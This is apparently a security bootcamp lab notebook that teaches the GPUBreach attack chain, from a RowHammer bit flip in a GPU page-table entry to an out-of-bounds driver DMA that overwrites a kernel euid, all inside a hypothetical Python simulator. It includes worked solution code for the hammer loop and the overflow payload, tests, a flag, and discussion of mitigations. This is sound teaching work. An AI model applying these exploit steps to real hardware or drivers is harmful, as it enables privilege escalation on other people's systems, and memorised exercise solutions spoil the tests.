# %%
"""
# Day 7 — Section 3: GPU RowHammer

This lab uses a clearly labelled hypothetical composite simulator to connect a
GPU-memory RowHammer bit flip to page-table corruption, DMA memory unsafety, and
privilege escalation. It does not require vulnerable production hardware.

<!-- toc -->

## Content & Learning Objectives

### GPUBreach attack chain

> **Learning Objectives**
> - Explain the assumptions needed to target a useful GPU-memory bit flip
> - Trace GPU virtual memory, PTE aperture selection, IOMMU checks, and DMA
> - Drive the simulated attack chain from RowHammer to privilege escalation
> - Identify mitigations that break specific stages of the chain
"""

# %%
"""
## Setup

This simulator runs on a laptop with Python and `termcolor`; no GPU is needed.
At the bootcamp, you can also use your assigned machine.

Create `day7_answers.py` in `7.3-gpu-rowhammer/`. Copy each code cell with
its `# %%` line into that file and run
`python 7.3-gpu-rowhammer/smoke_test.py` before beginning.
"""
# %%
# Import the GPUBreach simulator.
import sys
from collections.abc import Callable
from pathlib import Path

_section_dir = Path(__file__).resolve().parent
if str(_section_dir) not in sys.path:
    sys.path.insert(0, str(_section_dir))

_root = next(p for p in Path(__file__).resolve().parents if (p / "aisb_utils").is_dir())
if str(_root) not in sys.path:
    sys.path.insert(0, str(_root))

from aisb_utils import report
from gpubreach_sim import *

# %%
"""
## GPUBreach: RowHammer to root

In this lab you will walk through a simplified *GPUBreach* attack chain end-to-end against a simulated GDDR6 + NVIDIA-style driver stack. The chain fuses several well-known primitives into a single full-system compromise:

1. A **RowHammer** bit flip in GPU DRAM corrupts the **aperture bit** of a GPU page-table entry, silently redirecting the page from local VRAM to host system memory.
2. The next GPU DMA against that virtual address crosses PCIe into a **driver-managed DMA buffer** on the CPU side.
3. An **out-of-bounds write** in the driver's fast path allows the DMA payload to overflow the buffer into an **adjacent kernel credential struct**.
4. The attacker sets their `euid` to 0 and escalates to **root**, with the IOMMU enabled the whole time.

The real [GPUBreach](https://gpubreach.ca/) (IEEE S&P 2026) got root on an RTX A6000, also with the IOMMU enabled. Two of its steps are different:

- The bit flip hits the *frame number* of the page-table entry (PTE), not the aperture bit. The PTE then points to another page table, so the attacker can write PTEs and choose aperture and address freely.
- The DMA itself overflows nothing. It changes a length in a message for the driver. The driver, running on the CPU, trusts that length and writes past the end of a buffer of its own. This overwrites pointers that let the attacker write to the credentials.

Everything runs inside `gpubreach_sim/`, a small Python package that models GDDR6 rows, GPU PTEs, an IOMMU, and a driver page. You will *not* modify the simulator. You will implement the chain from the outside, in small steps.

The lab is structured as **many bite-sized exercises**, each with a test you can run to know you got it right. It is split into:

- **Phase 1, Understanding** (30 min, no code): four comprehension questions that explain what's going on before you start writing code.
- **Phase 2, Must-finish track** (~30–45 min): five tiny coding exercises, one per step of the chain. Together they drive the attack from bit flip to printed flag.
- **Phase 3, Stretch track** (as much time as you have): seven optional bite-sized exercises that dig deeper into the primitives.
- **Phase 4, Debrief** (15 min): four open discussion questions.

If you only complete Phase 1 + Phase 2, you have seen the full chain from bit flip to root. The stretch exercises are a menu: pick what interests you, skip what doesn't. They are all short.

**Recommended reading (before the lab):**

- Lin et al., *[GPUHammer: Rowhammer Attacks on GPU Memories are Practical](https://gpuhammer.com/)* (USENIX Security 2025)
- Lin et al., *[GPUBreach: Privilege Escalation Attacks on GPUs using Rowhammer](https://gpubreach.ca/)* (IEEE S&P 2026, the attack this lab simplifies)
- Kim et al., *[Flipping Bits in Memory Without Accessing Them](https://onurmutlu.org/pub/dram-row-hammer_isca14.pdf)* (the original RowHammer paper)
- Seaborn & Dullien, *[Exploiting the DRAM rowhammer bug to gain kernel privileges](https://googleprojectzero.blogspot.com/2015/03/exploiting-dram-rowhammer-bug-to-gain.html)* (Project Zero's CPU-side PTE-flip exploit, the direct ancestor of GPUBreach)

### Phase 1: Understanding the chain (no code, 30 minutes)

Four short comprehension questions on the four primitives the chain stitches together. You answer them in your answers file.

> **Learning Objectives**
> - Explain DRAM row organisation and the RowHammer activation threshold
> - Describe the layout of a GPU PTE and the role of the aperture bit
> - Argue precisely why the IOMMU does not block this DMA write
> - Trace how a driver OOB write turns into a privilege escalation

### Phase 2: Must-finish: driving the attack to root

Exactly five bite-sized coding exercises, each with a test, one per step of the chain. Together they bit-flip a PTE, re-walk it through the GPU MMU, and DMA an oversized payload into a kernel cred struct to get root.

> **Learning Objectives**
> - Compute aggressor rows for double-sided hammering
> - Drive the hammer loop in cycle-accurate terms
> - Force the GPU MMU to pick up the corrupted entry
> - Craft a payload that exploits an intra-page OOB
> - Observe an end-to-end privilege escalation

### Phase 3: Stretch: digging into the primitives

Optional short exercises: decode PTEs by hand, inspect the flipped bit, budget the hammer timing, prove the IOMMU does exactly what it claims (and no more), and craft payloads for any offset.

> **Learning Objectives**
> - Work with PTE byte layouts at the bit level
> - Reason about hammer economics under refresh constraints
> - Distinguish IOMMU page-level enforcement from sub-page bounds checking
> - Understand why the cred struct sits where the attack needs it

### Phase 4: Debrief (discussion)

Open-ended questions linking the lab back to real-world attack timing, ECC protection, IOMMU limits, and how an attacker would find the target PTE row without privileged access.
"""

# %%
"""
## Initial environment inspection

Start by creating an environment and inspecting the initial state to understand what we're working with.
"""
# %%
env = make_environment()

print("── Initial GPUBreach environment ──")
print(f"  PTE victim row      = {PTE_ROW} (DRAM row holding the target PTE)")
print(f"  PTE offset in row   = {PTE_OFFSET_IN_ROW} bytes from row start")
print(f"  GPU virtual address = 0x{VICTIM_GPU_VADDR:x} "
      f"(resolves via the PTE we'll corrupt)")
print(f"  PTE aperture        = {env.victim_pte.aperture} "
      f"(0 = GPU VRAM, 1 = system memory)")
print(f"  Kernel euid         = {env.kernel_cred.euid} "
      f"(0 would mean root)")
print(f"  Hammer threshold    = {HAMMER_THRESHOLD_ACTIVATIONS:,} "
      f"activations per aggressor")
print(f"  ACTIVATE-PRECHARGE  = {ACTIVATE_PRECHARGE_NS} ns")
print(f"  Refresh window      = {REFRESH_WINDOW_MS} ms")
print(f"  Driver buffer size  = {DRIVER_BUFFER_SIZE} bytes "
      f"(cred struct at offset {CRED_OFFSET} in a {PAGE_SIZE} byte page)")


# %%
"""
## Simulator cheat sheet

The `gpubreach_sim` package is the simulated target; you will never edit
it, you will only *call into it* from your answers file. This cheat sheet
lists every symbol you'll touch, so you can refer back instead of hunting
through the imports.

**Entry points**

- `make_environment() -> Environment`: build a fresh target. Re-run any
  time you want a clean slate (useful between failed attempts).
- `env = make_environment()`: the `Environment` you'll mutate across the
  chain.
- `env.check_all()`: print a stage-by-stage report and, if all four
  stages succeeded, the flag.

**Attacker knowledge (constants you use as-is)**

- `PTE_ROW`: DRAM row holding the victim PTE (Page Table Entry).
- `PTE_OFFSET_IN_ROW`: byte offset of the PTE inside that row.
- `VICTIM_GPU_VADDR`: GPU virtual address whose PTE we corrupt.
- `FLAG`: the success flag (printed by `env.check_all()` on success).

**DRAM primitives**, on `env.dram` (class `DRAM`):

- `env.dram.hammer_once(aggressor_a, aggressor_b) -> int`: one round of
  double-sided hammering; returns the nanoseconds it cost. Only leaks
  charge into the victim row when `|a - b| == 2`.
- `env.dram.has_flipped(victim_row) -> bool`: True once a flip has
  landed in that row.
- `env.dram.read(row, offset, length) -> bytes`: read raw bytes from
  DRAM (used in the stretch track).
- `HAMMER_THRESHOLD_ACTIVATIONS`, `ACTIVATE_PRECHARGE_NS`,
  `REFRESH_WINDOW_MS`, `ROW_SIZE_BYTES`, `ROWS_PER_BANK`: DRAM
  parameters.

**GPU page-table primitives**, on `env.page_table` (class
`GPUPageTable`):

- `env.page_table.cached_pte`: the live PTE the GPU MMU is using. Has
  fields `.valid`, `.aperture`, `.physical_frame`.
- `env.page_table.sync_from_dram(env.dram)`: re-read the PTE from DRAM
  (models a TLB miss / invalidation).
- `APERTURE_GPU_LOCAL` (= 0), `APERTURE_SYSTEM` (= 1), `APERTURE_BIT_POS`
  (= 1), `PTE_BYTES` (= 8): PTE layout constants.

**Driver / DMA primitives**

- `perform_gpu_dma(data, gpu_vaddr, page_table, iommu, gpu_dram,
  driver_page)`: the vulnerable driver fast path. Translates `gpu_vaddr`
  through the page table and performs the DMA. No length clamp.
- `env.iommu.validate(target_page, offset, length) -> bool`: probe the
  IOMMU's decision without actually performing a DMA (used in
  Exercise 7.3.14).
- `env.driver_page`: the host DMA-mapped page (class `DriverPage`).
- `env.kernel_cred.is_root() -> bool`: True iff the cred struct's euid
  is 0.
- `DRIVER_BUFFER_SIZE` (= 128), `CRED_OFFSET` (= 128), `PAGE_SIZE`
  (= 4096): layout of the driver page.

Every call above is backed by a short docstring inside `gpubreach_sim/`
if you want to see what it does exactly.
"""


# %%
"""
## Phase 1: Understanding (30 min, no code)

Read each of the four comprehension exercises below and answer the
questions (plain-text comments in your answers file are fine). The
collapsed reference answers are there for when you finish, not to short-
circuit your thinking.

### Exercise 7.3.1: DRAM row organisation and the RowHammer threshold

> **Difficulty**: 2/5
> **Importance**: 5/5

A DRAM bank is a 2D grid of capacitor cells: rows of DRAM cells share a
single **row buffer**. Issuing an `ACTIVATE` copies a whole row into that
buffer. `PRECHARGE` closes the row. Every `ACTIVATE` perturbs
neighbouring rows a little; charge leaks across word-line coupling.

**Double-sided hammering** opens both `victim - 1` and `victim + 1` in
rapid succession so leakage piles up on both sides of the victim.
Accumulated leakage past a per-cell threshold flips a bit.

The device refreshes every row within `tREFW` (at most 32ms in GDDR6, 64ms
in this simulator). If the attacker can't reach the flip threshold inside
that window, the leakage is wiped.

<details>
<summary><b>Question 7.3.1a:</b> Why two aggressors instead of one?</summary>

Double-sided leaks charge into the victim from both sides every round, so
each aggressor needs fewer ACTIVATEs: about 8,500 instead of 13,000 on an
RTX A6000 with GDDR6 ([GDDRHammer](https://gddr.fail/)).

The simulator's 150,000 is close to DDR3 (139,000). GDDR6 flips much
sooner, but it also defends itself: it refreshes the neighbours of rows
that are activated often (*target row refresh*, TRR). On the A6000 it
tracks 16 rows per bank, so GPUHammer had to hammer at least 17 rows in
turn. The simulator leaves TRR out.
</details>

<details>
<summary><b>Question 7.3.1b:</b> What does the refresh window buy the defender, and why is it not enough?</summary>

It caps how long an attacker has to accumulate ACTIVATEs. In the
simulator, 150k rounds × 2 × 65ns ≈ 20ms of hammering, comfortably inside
the 64ms window. On an RTX A6000 the window is only about 23ms, but about
13,000 ACTIVATEs of one row are enough. GPUHammer reached 16,000 per
window, [GPUThor](https://gputhor.com/) 110,000. Refreshing faster costs
bandwidth and still only moves the bar.
</details>

<details>
<summary><b>Vocabulary: tREFI vs tREFW</b></summary>

- **tREFI** (~1.9µs on GDDR6): interval between REFRESH commands.
- **tREFW** (at most 32ms on GDDR6, 64ms in this lab): the time in which
  every row gets refreshed at least once.

When this lab says "64ms refresh window" it means tREFW.
</details>
"""

# %%
"""
### Exercise 7.3.2: GPU PTEs and the aperture bit

> **Difficulty**: 2/5
> **Importance**: 5/5

The GPU has its own MMU (memory management unit - translates virtual memory addresses into physical memory locations) with 8-byte PTEs stored in VRAM. Each PTE holds:

* a **valid** bit,
* an **aperture** bit: 0 = page lives in GPU VRAM, 1 = page lives in
  host system memory (reached over PCIe),
* a physical frame number (PFN),
* permission / cache-control flags.

A single bit flip changes the *target memory space* of every subsequent
DMA through that virtual address.

<details>
<summary><b>Question 7.3.2a:</b> Suppose SECDED ECC (an error-correcting code) is switched on for the GPU's memory. Does that stop this attack?</summary>

It stops the attack of this lab. SECDED corrects 1-bit flips and detects
2-bit flips within a codeword, and the lab flips only one bit. GPUHammer
and GPUBreach also ran with ECC off, the usual setting on cards like the
RTX A6000.

In 2026, [GPUThor](https://gputhor.com/) got root on an RTX A6000 with ECC
on, by flipping 2 or 3 bits in one codeword. Three flips are silently
"corrected" to wrong data. Two are detected, but the attacker's GPU
program runs on for about 10ms, long enough to use the corrupted PTE.

So ECC is worth turning on: it slows the attack down (four days of
preparation instead of about a minute). But it does not stop it.
</details>

<details>
<summary><b>Question 7.3.2b:</b> After the aperture flips, the PFN bits in the PTE are unchanged. Why does the attacker still end up writing to a <em>useful</em> CPU page?</summary>

Because they picked a PTE whose PFN matches the driver's DMA buffer. With
the IOMMU on, the GPU sends the PFN as an I/O virtual address, so it has
to match the address under which the driver mapped the buffer, not the
physical page behind it. The coincidence is engineered, not luck. In this
lab `make_environment()` bakes it in. The real GPUBreach doesn't need it:
there, the attacker writes the PFN too.
</details>
"""

# %%
"""
### Exercise 7.3.3: Why the IOMMU does not block this write

> **Difficulty**: 3/5
> **Importance**: 5/5

The IOMMU (Intel VT-d / AMD-Vi) enforces **page-granular** DMA isolation:
"this device may read/write this host physical page." It does not look
inside the page.

On the GPUBreach DMA the transaction comes from the GPU's PCIe address
(bus, device, function) and targets the driver's DMA-mapped page,
legitimately mapped for that device. The IOMMU signs off.

<details>
<summary><b>Question 7.3.3a:</b> What granularity does the IOMMU enforce, and why does that leave the OOB write unblocked?</summary>

Page-level (4KB). It asks "is this page mapped for this device?" It does
not ask "is the write staying inside a sub-page software buffer?"
Enforcing sub-page bounds is the kernel's job (the driver's, in this
case), and that check is missing.
</details>

<details>
<summary><b>Question 7.3.3b:</b> Would PASID (every DMA carries a process ID) or ATS (the device caches translations) change this?</summary>

Not here. With PASID, the IOMMU can use one page table per process. That
narrows *which* pages a device may touch, but does not enforce bounds
inside a legitimately mapped page. ATS even weakens the check: the IOMMU
lets through requests that the device marks as already translated, so a
compromised GPU can reach pages that were never mapped for it.
</details>
"""

# %%
"""
### Exercise 7.3.4: Driver OOB to privilege escalation

> **Difficulty**: 3/5
> **Importance**: 4/5

The last link is a classic heap-adjacent out-of-bounds write. The
driver's DMA fast path copies caller-controlled `len(data)` bytes into
the DMA buffer at offset 0. It does not clamp `len(data)` to the
buffer's declared size. Immediately after the buffer, in the same page,
sits a kernel credential struct. Writing 0 into its `euid` gives the
caller root.

<details>
<summary><b>Question 7.3.4a:</b> Which CWE best captures the driver bug?</summary>

**CWE-787: Out-of-bounds Write.** The write stays inside the allocated
page (IOMMU satisfied) but passes the software-defined end of the
buffer. Secondary fits: CWE-20 (missing input validation), CWE-119
(improper restriction of operations within buffer bounds).
</details>

<details>
<summary><b>Question 7.3.4b:</b> Which kernel memory-safety mitigations <em>would</em> catch this, and which would not?</summary>

**Catch it**: a driver rewritten in Rust if the DMA length comes from a
bounds-checked slice, SLAB hardening that moves the cred struct elsewhere.

**Don't catch it**: IOMMU (too coarse), KASAN (checks the CPU's loads and
stores, not a device's, and has no redzone between two structs in one
allocation), stack canaries (no stack frame),
W^X / NX (data-only corruption), CFI / shadow stacks (no indirect call
redirection), SMEP / SMAP (protect against *CPU* user→kernel mistakes,
not PCIe DMA).
</details>
"""

# %%
"""
## Phase 2: Must-finish: driving the attack to root

Five tiny coding exercises, one for each step in the chain. Each has a
test you run immediately after. Budget ~30–45 minutes total. At the end,
`env.check_all()` prints the flag.

| # | Step | What you write |
|---|------|----------------|
| 7.3.5 | Pick the right DRAM rows to hammer | `find_aggressors(victim_row)` |
| 7.3.6 | Hammer until a bit flips | `hammer_until_flip(dram, a, b, row)` |
| 7.3.7 | Make the GPU MMU pick up the flip | `trigger_pte_refresh(env)` |
| 7.3.8 | Build an oversized DMA payload | `craft_overflow_payload(new_euid=0)` |
| 7.3.9 | Fire the DMA and confirm root | `escalate_privileges(env, payload)` |

**Expected output when Phase 2 succeeds.** After running every cell
through to `env.check_all()`, your terminal should look like this (exact
numbers for rounds/ns will match on every machine because the flip row
is deterministic):

```text
Ex 7.3.5: aggressors for PTE_ROW=4242 → 4241, 4243
  Aggressor geometry correct!
Ex 7.3.6: flipped=True after 150,000 rounds (19.50 ms)
  Hammer loop and cycle accounting correct!
Ex 7.3.7: aperture 0 → 1 (expected 0 → 1)
  PT resync propagated the flip!
Ex 7.3.8: payload=132 bytes (128 filler + 4 euid)
  Payload layout correct!
Ex 7.3.9: root achieved? True
  End-to-end escalation succeeded!
── GPUBreach attack chain ──
  ✓ Stage 1 — aggressor rows identified
  ✓ Stage 2 — flip landed inside the 64ms refresh window
  ✓ Stage 3 — aperture bit flipped in the live PTE
  ✓ Stage 4 — OOB DMA wrote euid=0 into the cred struct

  🎉 All stages succeeded — root achieved.
  FLAG{gpubreach_rowhammer_aperture_oob_root}
```

Phase 2 runs in about a second. If the cell of Exercise 7.3.6 never
finishes, your loop doesn't stop at `max_rounds`. If it prints
`flipped=False after 2,000,000 rounds`, check the rows from Exercise 7.3.5.
"""

# %%
"""
### Exercise 7.3.5: Aggressor rows for double-sided hammering

> **Difficulty**: 1/5
> **Importance**: 3/5

Given the row that holds the target PTE, return the two aggressor rows
that sandwich it. `DRAM.hammer_once(agg_a, agg_b)` only leaks into the
victim row when `|agg_a - agg_b| == 2` with the victim between them.
"""
# %%
def find_aggressors(victim_row: int) -> tuple[int, int]:
    """Return the two aggressor rows for double-sided hammering."""
    if "SOLUTION":
        return (victim_row - 1, victim_row + 1)
    else:
        # TODO: Return (aggressor_a, aggressor_b) such that victim_row is between them
        # and |aggressor_a - aggressor_b| == 2
        return (0, 0)


agg_a, agg_b = find_aggressors(PTE_ROW)
print(f"Ex 7.3.5: aggressors for PTE_ROW={PTE_ROW} → {agg_a}, {agg_b}")


@report
def test_find_aggressors(solution: Callable[[int], tuple[int, int]]):
    for victim in [PTE_ROW, 100, 7777, 42]:
        a, b = solution(victim)
        assert abs(a - b) == 2, (
            f"aggressors for victim={victim} must differ by 2, got ({a}, {b})"
        )
        assert (a + b) // 2 == victim, (
            f"victim={victim} must lie between aggressors, midpoint was "
            f"{(a + b) // 2}"
        )
    print("  Aggressor geometry correct!")


test_find_aggressors(find_aggressors)

env.stage1_aggressors_ok = True

# %%
"""
### Exercise 7.3.6: Hammer until a bit flips

> **Difficulty**: 2/5
> **Importance**: 4/5

Drive the hammer loop. Call `dram.hammer_once(agg_a, agg_b)` repeatedly
until `dram.has_flipped(victim_row)` becomes True, or until you have done
`max_rounds` rounds. Return a dict with keys "flipped", "rounds",
"total_ns".
"""
# %%
def hammer_until_flip(dram: DRAM, agg_a: int, agg_b: int, victim_row: int, max_rounds: int = 2_000_000) -> dict:
    """Drive the DRAM into a RowHammer flip on ``victim_row``."""
    if "SOLUTION":
        total_ns = 0
        rounds = 0
        while not dram.has_flipped(victim_row) and rounds < max_rounds:
            round_ns = dram.hammer_once(agg_a, agg_b)
            total_ns += round_ns
            rounds += 1
        return {
            "flipped": dram.has_flipped(victim_row),
            "rounds": rounds,
            "total_ns": total_ns
        }
    else:
        # TODO:
        # 1. Initialise total_ns and rounds counters.
        # 2. While `dram.has_flipped(victim_row)` is False (and you are
        #    below `max_rounds`):
        #      - call dram.hammer_once(agg_a, agg_b)
        #      - add its return value (nanoseconds) to total_ns
        #      - increment rounds
        # 3. Return {"rounds": rounds, "total_ns": total_ns,
        #            "flipped": dram.has_flipped(victim_row)}
        return {"rounds": 0, "total_ns": 0, "flipped": False}


flip_run = hammer_until_flip(env.dram, agg_a, agg_b, PTE_ROW)
print(
    f"Ex 7.3.6: flipped={flip_run['flipped']} after "
    f"{flip_run['rounds']:,} rounds "
    f"({flip_run['total_ns'] / 1_000_000:.2f} ms)"
)


@report
def test_hammer_until_flip(solution: Callable[..., dict]):
    fresh = make_environment()
    victim = fresh.dram.flip_location[0]
    a, b = victim - 1, victim + 1
    res = solution(fresh.dram, a, b, victim)
    assert res["flipped"], f"expected a flip to land, got {res}"
    assert res["rounds"] >= HAMMER_THRESHOLD_ACTIVATIONS, (
        f"expected at least {HAMMER_THRESHOLD_ACTIVATIONS:,} rounds, "
        f"got {res['rounds']:,}"
    )
    expected_ns = res["rounds"] * 2 * ACTIVATE_PRECHARGE_NS
    assert res["total_ns"] == expected_ns, (
        f"total_ns must accumulate hammer_once return; "
        f"expected {expected_ns}, got {res['total_ns']}"
    )
    assert res["total_ns"] / 1_000_000 < REFRESH_WINDOW_MS, (
        f"the loop must stop when the bit flips; {res['rounds']:,} rounds take "
        f"longer than the {REFRESH_WINDOW_MS}ms refresh window"
    )

    # Rows 0 and 5 flip nothing, so the loop must give up after max_rounds.
    class CountingDRAM(DRAM):
        rounds = 0

        def hammer_once(self, aggressor_a: int, aggressor_b: int) -> int:
            self.rounds += 1
            assert self.rounds <= 10_000, (
                "no bit flips here, so the loop must give up after "
                "max_rounds=1000 rounds, but it goes on"
            )
            return super().hammer_once(aggressor_a, aggressor_b)

    no_flip = solution(CountingDRAM.zeros(), 0, 5, victim, max_rounds=1000)
    assert not no_flip["flipped"], "no bit has flipped, so 'flipped' must be False"
    print("  Hammer loop and cycle accounting correct!")


test_hammer_until_flip(hammer_until_flip)

env.stage2_flipped_in_refresh_window = (
    flip_run["flipped"]
    and flip_run["total_ns"] / 1_000_000 < REFRESH_WINDOW_MS
)

# %%
"""
### Exercise 7.3.7: Force the MMU to re-walk the flipped PTE

> **Difficulty**: 1/5
> **Importance**: 4/5

The DRAM bit is flipped, but the GPU MMU's cached copy still says
"aperture = GPU VRAM". Call `page_table.sync_from_dram(env.dram)` to
re-read the PTE bytes from DRAM, then return the `(before, after)` pair
of aperture values.

A real attacker triggers this re-walk with a GPU context switch, an
explicit TLB flush from the driver, or simply by waiting for the cache
line to be evicted.
"""
# %%
def trigger_pte_refresh(env: Environment) -> tuple[int, int]:
    """Resync the PT from DRAM. Return (before_aperture, after_aperture)."""
    if "SOLUTION":
        before = env.page_table.cached_pte.aperture
        env.page_table.sync_from_dram(env.dram)
        after = env.page_table.cached_pte.aperture
        return (before, after)
    else:
        # TODO: Capture before value, call sync_from_dram, capture after value
        return (0, 0)


before, after = trigger_pte_refresh(env)
print(f"Ex 7.3.7: aperture {before} → {after} (expected 0 → 1)")


@report
def test_trigger_pte_refresh(solution: Callable[[Environment], tuple[int, int]]):
    fresh = make_environment()
    # Hammer it directly (so we test *only* the refresh step in isolation).
    v = fresh.dram.flip_location[0]
    while not fresh.dram.has_flipped(v):
        fresh.dram.hammer_once(v - 1, v + 1)
    assert fresh.page_table.cached_pte.aperture == APERTURE_GPU_LOCAL, (
        "cached PTE must still be stale before sync_from_dram runs"
    )
    pair = solution(fresh)
    assert pair == (APERTURE_GPU_LOCAL, APERTURE_SYSTEM), (
        f"expected (0, 1), got {pair}"
    )
    assert fresh.page_table.cached_pte.aperture == APERTURE_SYSTEM, (
        "after refresh, cached_pte must reflect APERTURE_SYSTEM"
    )
    print("  PT resync propagated the flip!")


test_trigger_pte_refresh(trigger_pte_refresh)

env.stage3_aperture_changed = (before, after) == (
    APERTURE_GPU_LOCAL,
    APERTURE_SYSTEM,
)

# %%
"""
### Exercise 7.3.8: Craft the OOB DMA payload

> **Difficulty**: 2/5
> **Importance**: 5/5

You need a byte string for the DMA payload such that:

1. Its length is exactly `DRIVER_BUFFER_SIZE + 4` bytes. The first
   `DRIVER_BUFFER_SIZE` bytes fill the driver buffer; the last 4 bytes
   overflow into the `euid` field of the cred struct.
2. The last 4 bytes encode the integer `0` (root's euid) as a 4-byte
   little-endian number, matching how `KernelCred.euid` is serialised.

You can put any content in the first `DRIVER_BUFFER_SIZE` bytes. The
convention is to use `b"A"` so the hexdump is easy to read.
"""
# %%
def craft_overflow_payload(new_euid: int = 0) -> bytes:
    """Return a DMA payload that overflows the driver buffer into euid."""
    if "SOLUTION":
        return b"A" * DRIVER_BUFFER_SIZE + new_euid.to_bytes(4, "little")
    else:
        # TODO:
        # 1. Fill `DRIVER_BUFFER_SIZE` bytes (e.g. b"A" repeated).
        # 2. Append the little-endian 4-byte encoding of `new_euid`.
        # 3. Return filler + euid_bytes.
        return b""


payload = craft_overflow_payload()
print(
    f"Ex 7.3.8: payload={len(payload)} bytes "
    f"({DRIVER_BUFFER_SIZE} filler + 4 euid)"
)


@report
def test_craft_overflow_payload(solution: Callable[..., bytes]):
    p = solution()
    assert isinstance(p, (bytes, bytearray)), (
        f"payload must be bytes, got {type(p).__name__}"
    )
    assert len(p) == DRIVER_BUFFER_SIZE + 4, (
        f"expected {DRIVER_BUFFER_SIZE + 4} bytes, got {len(p)}"
    )
    assert int.from_bytes(p[-4:], "little") == 0, (
        f"last 4 bytes should encode euid=0 little-endian, "
        f"got {p[-4:].hex()}"
    )
    # Parameterised euid should round-trip.
    p2 = solution(42)
    assert int.from_bytes(p2[-4:], "little") == 42, (
        f"parameterised new_euid should be respected, got {p2[-4:].hex()}"
    )
    print("  Payload layout correct!")


test_craft_overflow_payload(craft_overflow_payload)

# %%
"""
### Exercise 7.3.9: Fire the DMA and confirm root

> **Difficulty**: 1/5
> **Importance**: 5/5

Hand the payload to `perform_gpu_dma`. The simulator resolves the PTE,
validates the transaction with the IOMMU (which approves, since the page is
mapped), and writes the payload into the driver page. The overflow lands
on the cred struct and `env.kernel_cred.is_root()` flips to True.

Call `perform_gpu_dma` with the positional arguments
`(payload, VICTIM_GPU_VADDR, env.page_table, env.iommu, env.dram,
env.driver_page)`, then return `env.kernel_cred.is_root()`.
"""
# %%
def escalate_privileges(env: Environment, payload: bytes) -> bool:
    """Perform the DMA. Return True iff the cred struct now shows root."""
    if "SOLUTION":
        perform_gpu_dma(payload, VICTIM_GPU_VADDR, env.page_table,
                       env.iommu, env.dram, env.driver_page)
        return env.kernel_cred.is_root()
    else:
        # TODO:
        # 1. Call perform_gpu_dma(payload, VICTIM_GPU_VADDR,
        #    env.page_table, env.iommu, env.dram, env.driver_page).
        # 2. Return env.kernel_cred.is_root().
        return False


rooted = escalate_privileges(env, payload)
print(f"Ex 7.3.9: root achieved? {rooted}")


@report
def test_escalate_privileges(solution: Callable[..., bool]):
    # Build a fresh chain-completed env (DRAM flipped + PT resynced)
    # so the solution is exercised in isolation.
    fresh = make_environment()
    v = fresh.dram.flip_location[0]
    while not fresh.dram.has_flipped(v):
        fresh.dram.hammer_once(v - 1, v + 1)
    fresh.page_table.sync_from_dram(fresh.dram)
    # Build an overflow payload directly so the test is independent of
    # Exercise 7.3.8 still being defined in the caller's namespace.
    overflow_payload = b"A" * DRIVER_BUFFER_SIZE + (0).to_bytes(4, "little")
    assert not fresh.kernel_cred.is_root(), (
        "sanity: cred must start non-root"
    )
    ok = solution(fresh, overflow_payload)
    assert ok is True, "escalate_privileges should return True on success"
    assert fresh.kernel_cred.is_root(), (
        "kernel_cred.euid should be 0 after the OOB write"
    )
    # Test idempotency-ish: a payload that does NOT overflow must not root.
    fresh2 = make_environment()
    while not fresh2.dram.has_flipped(v):
        fresh2.dram.hammer_once(v - 1, v + 1)
    fresh2.page_table.sync_from_dram(fresh2.dram)
    tiny = b"A" * (DRIVER_BUFFER_SIZE - 1)  # no overflow
    ok2 = solution(fresh2, tiny)
    assert ok2 is False, (
        "a payload shorter than DRIVER_BUFFER_SIZE must NOT escalate"
    )
    print("  End-to-end escalation succeeded!")


test_escalate_privileges(escalate_privileges)

env.stage4_root_obtained = rooted

# %%
"""
### Print the flag

If every stage above succeeded, `env.check_all()` prints the flag.
Otherwise it tells you which stage still needs work.
"""
# %%
env.check_all()

# %%
"""
## Phase 3: Stretch: digging into the primitives (Optional)

Optional exercises for deeper understanding. Each is short and independent.

### Exercise 7.3.10 (Optional): Decode a PTE by hand

> **Difficulty**: 2/5
> **Importance**: 3/5

Prove you understand the PTE byte layout by parsing an 8-byte PTE into a
dict of the form `{"valid": bool, "aperture": int, "physical_frame": int}`
without using `gpubreach_sim.pte.decode_pte`.

Recall the layout (from the PTE module docstring):

* byte 0: flags (bit 0 = valid, bit 1 = aperture, bits 2–7 reserved)
* bytes 1–6: 48-bit little-endian physical frame number
* byte 7: reserved
"""
# %%
def decode_pte_manually(raw: bytes) -> dict:
    """Hand-decoded PTE; do not call gpubreach_sim.decode_pte."""
    if "SOLUTION":
        assert len(raw) == PTE_BYTES
        flags = raw[0]
        return {
            "valid": bool(flags & 1),
            "aperture": (flags >> APERTURE_BIT_POS) & 1,
            "physical_frame": int.from_bytes(raw[1:7], "little"),
        }
    else:
        # TODO: pick apart raw[0], raw[1:7], bit by bit.
        return {"valid": False, "aperture": 0, "physical_frame": 0}


# A sample PTE: valid=1, aperture=1, PFN=0xABCDEF
sample = bytes([0b0000_0011]) + (0xABCDEF).to_bytes(6, "little") + b"\x00"
print(f"Ex 7.3.10: decoded = {decode_pte_manually(sample)}")


@report
def test_decode_pte_manually(solution: Callable[[bytes], dict]):
    sample = bytes([0b0000_0011]) + (0xABCDEF).to_bytes(6, "little") + b"\x00"
    got = solution(sample)
    assert got["valid"] is True, f"'valid' should be True, got {got['valid']}"
    assert got["aperture"] == 1, f"'aperture' should be 1, got {got['aperture']}"
    assert got["physical_frame"] == 0xABCDEF, (
        f"'physical_frame' should be 0xABCDEF, got {got['physical_frame']:#x}"
    )
    # aperture=0, valid=1 case
    other = bytes([0b0000_0001]) + (1).to_bytes(6, "little") + b"\x00"
    got2 = solution(other)
    assert got2 == {"valid": True, "aperture": 0, "physical_frame": 1}, (
        f"expected valid=True, aperture=0, physical_frame=1, got {got2}"
    )
    # invalid
    inv = bytes(8)
    got3 = solution(inv)
    assert got3["valid"] is False, "all-zero PTE must be invalid"
    # reserved bits set, and a frame number that needs all 6 bytes
    for flags, valid, aperture in [(0b1111_1100, False, 0), (0b1111_1111, True, 1)]:
        got4 = solution(bytes([flags]) + (0x123456789ABC).to_bytes(6, "little") + b"\xff")
        assert got4 == {"valid": valid, "aperture": aperture, "physical_frame": 0x123456789ABC}, (
            "reserved bits belong to no field, and the frame number has 48 bits: "
            f"expected {valid}, {aperture}, 0x123456789abc, "
            f"got {got4['valid']}, {got4['aperture']}, {got4['physical_frame']:#x}"
        )
    print("  Hand-decoded PTE matches the simulator's decode!")


test_decode_pte_manually(decode_pte_manually)


# %%
"""
### Exercise 7.3.11 (Optional): Inspect the exact flipped bit

> **Difficulty**: 2/5
> **Importance**: 3/5

Compare the PTE's raw bytes in DRAM before and after the RowHammer flip
and return the set of (byte_offset, bit_position) pairs that changed.
There should be exactly one.

